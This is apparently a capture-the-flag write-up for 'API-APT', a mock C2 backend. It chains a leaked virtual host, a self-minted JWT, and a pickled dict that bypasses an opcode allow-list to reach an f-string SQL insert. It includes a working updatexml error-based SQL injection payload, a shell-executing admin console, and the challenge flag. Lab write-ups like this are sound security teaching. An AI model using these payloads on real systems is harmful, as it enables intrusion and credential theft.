# API-APT Writeup

## Overview

API-APT is an "APT" C2 backend hidden behind nginx. The user flag comes from chaining four things: a hidden virtual host leaked by the landing page, a `victim` JWT anyone can mint, a pickle allow-list that blocks RCE but still lets a plain dict carry SQL injection into an f-string `INSERT`, and an admin-only `/api/console` that runs shell commands. Error-based SQLi leaks the stored `admin` JWT, which unlocks the console and gives command execution as `legion`.

## Find the API

The landing page (any Host) is a ransomware note. It links to `http://0956541ed4e90c2232039153bfe8f4ed398dea8a.hacked/api/decrypt`, leaking the vhost the API is bound to. Send `Host: 0956541ed4e90c2232039153bfe8f4ed398dea8a.hacked` and `/api/routes` lists the endpoints.

## Victim token

`POST /api/install_rat` with a valid-looking body returns a `victim` JWT:

```json
{
	"ip": "1.2.3.4",
	"timestamp": 1,
	"machine_id": "00000000000000000000000000000000"
}
```

## Pickle allow-list -> SQL injection

`POST /api/fingerprint` base64-decodes a pickle and rejects dangerous opcodes (`GLOBAL`, `REDUCE`, `STACK_GLOBAL`, `BUILD`, …), so pickle RCE is out. But a plain dict pickles to only safe opcodes, and the server splices its string values into an `INSERT` with an f-string:

```python
query = f"INSERT INTO fingerprints (...) VALUES ('{data['FINGERPRINT_ID']}', ...)"
```

So a safe pickled dict whose `FINGERPRINT_ID` breaks out of the quotes is SQL injection, and the 500 handler returns the DB error — error-based extraction. The seeded `admin` JWT lives in `JWTs.token`; leak it 31 bytes at a time with `updatexml`:

```
x',(select updatexml(1,concat(0x7e,(select substring(token,OFF,31)
  from JWTs where role=0x61646d696e limit 1)),1)),'x','x','x')-- -
```

Each request echoes `~<31 chars>` in the XPATH error; walk `OFF` = 1, 32, 63, … and concatenate to recover the full admin JWT (no need for the signing secret — the real token is in the table).

## Admin console -> RCE

`POST /api/console` requires `role == "admin"` and runs `subprocess.run(cmd, shell=True)`. With the leaked admin JWT:

```json
{ "cmd": "cat /home/legion/user.txt" }
```

runs as `legion` and returns the user flag.

## Flag

```text
CYBLTZ2026{WtPVgVyVPj3EyLAO3B-pHNUqa-4i7cupnV_51AxVmwpIJ0-gPpnTniNmgzTP6CAuGuW8J_duIhoUDUADm_T89Q}
```

## Solve Script

[`solve.py`](solve.py) does the whole chain end to end (it needs `requests`):

```sh
python3 solve.py <CHALLENGE_HOST> 22031
```
